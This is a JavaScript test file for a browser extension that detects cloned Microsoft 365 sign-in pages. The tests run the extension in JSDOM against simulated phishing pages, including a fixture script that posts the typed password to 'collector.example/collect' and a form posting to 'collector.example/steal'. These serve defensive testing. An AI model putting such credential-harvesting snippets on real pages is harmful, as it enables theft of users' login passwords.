import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import { dirname, join } from "node:path";
import { test } from "node:test";
import { fileURLToPath } from "node:url";
import { JSDOM, VirtualConsole } from "jsdom";

const root = join(dirname(fileURLToPath(import.meta.url)), "..");
const contentScript = readFileSync(join(root, "scripts/content.js"), "utf8");
const detectionRules = JSON.parse(
  readFileSync(join(root, "rules/detection-rules.json"), "utf8")
);

const CLONE_MARKERS = `
  <input name="loginfmt" type="email" placeholder="Email">
  <!-- flowToken -->
  <link rel="stylesheet" href="https://aadcdn.msauth.net/shared/1.0/content/styles.css">
`;

function page(body, url) {
  return { url, html: `<!DOCTYPE html><html><head><title>Sign in to Microsoft 365</title></head><body>${body}</body></html>` };
}

async function runProtection(html, url) {
  const dom = new JSDOM(html, {
    url,
    runScripts: "dangerously",
    virtualConsole: new VirtualConsole(),
  });
  const { window } = dom;
  const observers = [];
  const NativeObserver = window.MutationObserver;
  window.MutationObserver = class extends NativeObserver {
    constructor(callback) {
      super(callback);
      observers.push(this);
    }
  };

  const logs = [];
  for (const level of ["log", "warn", "error"]) {
    window.console[level] = (...args) => {
      logs.push(args.map((part) => String(part)).join(" "));
    };
  }

  window.chrome = {
    runtime: {
      getURL: (path) => `chrome-extension://test/${path}`,
      sendMessage: (message, callback) => {
        const result = { success: false };
        if (typeof callback === "function") callback(result);
        return Promise.resolve(result);
      },
      onMessage: { addListener() {} },
    },
    storage: {
      local: {
        get(_keys, callback) {
          const result = {
            config: {
              enablePageBlocking: true,
              urlAllowlist: [],
              enableDeveloperConsoleLogging: true,
            },
          };
          if (typeof callback === "function") callback(result);
          return Promise.resolve(result);
        },
        set(_items, callback) {
          if (typeof callback === "function") callback();
          return Promise.resolve();
        },
      },
    },
  };

  window.fetch = async (requestUrl) => {
    if (String(requestUrl).includes("detection-rules.json")) {
      return {
        ok: true,
        json: async () => detectionRules,
      };
    }
    return { ok: false, status: 404, json: async () => ({}) };
  };

  // Eval instead of a <script> tag so the extension source is not part of
  // documentElement.outerHTML. Content scripts are not in the page DOM.
  window.eval(contentScript);

  const deadline = Date.now() + 4000;
  let blocked = false;
  while (Date.now() < deadline) {
    blocked = logs.some((line) =>
      line.includes("PROTECTION ACTIVE: Blocking page")
    );
    if (blocked) break;
    // These lines are logged only after the scan has finished reading
    // location.href. Closing earlier resumes that read against a dead window.
    const finished = logs.some(
      (line) =>
        line.includes("Page analysis result") ||
        line.includes("TRUSTED ORIGIN") ||
        line.includes("EXCLUDED TRUSTED DOMAIN") ||
        line.includes("No phishing scan needed") ||
        line.includes("CIPP reporting skipped") ||
        line.includes("CIPP reporting disabled")
    );
    if (finished) break;
    await new Promise((resolve) => setTimeout(resolve, 25));
  }

  await new Promise((resolve) => setTimeout(resolve, 30));
  for (const observer of observers) observer.disconnect();
  window.close();
  return { blocked, logs };
}

function tail(logs) {
  return logs.slice(-8).join("\n");
}

test("blocks a Microsoft login clone whose password is not inside a form", async () => {
  const { html, url } = page(
    `
      ${CLONE_MARKERS}
      <input type="password" id="pw">
      <button type="button" id="next">Next</button>
      <script>
        document.getElementById("next").onclick = function () {
          fetch("https://collector.example/collect", {
            method: "POST",
            body: document.getElementById("pw").value,
          });
        };
      </script>
    `,
    "https://contoso-portal.example/signin"
  );

  const result = await runProtection(html, url);
  assert.equal(result.blocked, true, tail(result.logs));
  assert.ok(
    result.logs.some((line) => line.includes("not owned by a form")),
    tail(result.logs)
  );
});

test("still blocks a password form that posts away from Microsoft", async () => {
  const { html, url } = page(
    `
      ${CLONE_MARKERS}
      <form action="https://collector.example/steal" method="post">
        <input type="password" name="passwd">
        <button type="submit">Sign in</button>
      </form>
    `,
    "https://contoso-portal.example/signin"
  );

  const result = await runProtection(html, url);
  assert.equal(result.blocked, true, tail(result.logs));
  assert.ok(
    result.logs.some((line) =>
      line.includes("does not contain login.microsoftonline.com")
    ),
    tail(result.logs)
  );
});

test("does not block a password owned by a form that posts to Microsoft", async () => {
  const { html, url } = page(
    `
      ${CLONE_MARKERS}
      <form action="https://login.microsoftonline.com/common/oauth2/v2.0/authorize" method="post">
        <input type="password" name="passwd">
        <button type="submit">Sign in</button>
      </form>
    `,
    "https://contoso-portal.example/signin"
  );

  const result = await runProtection(html, url);
  assert.equal(result.blocked, false, tail(result.logs));
});

test("does not block a formless password on a page that is not a Microsoft login", async () => {
  const html = `<!DOCTYPE html><html><body>
    <h1>Example</h1>
    <input type="password" id="pw">
  </body></html>`;

  const result = await runProtection(html, "https://example.com/account");
  assert.equal(result.blocked, false, tail(result.logs));
});
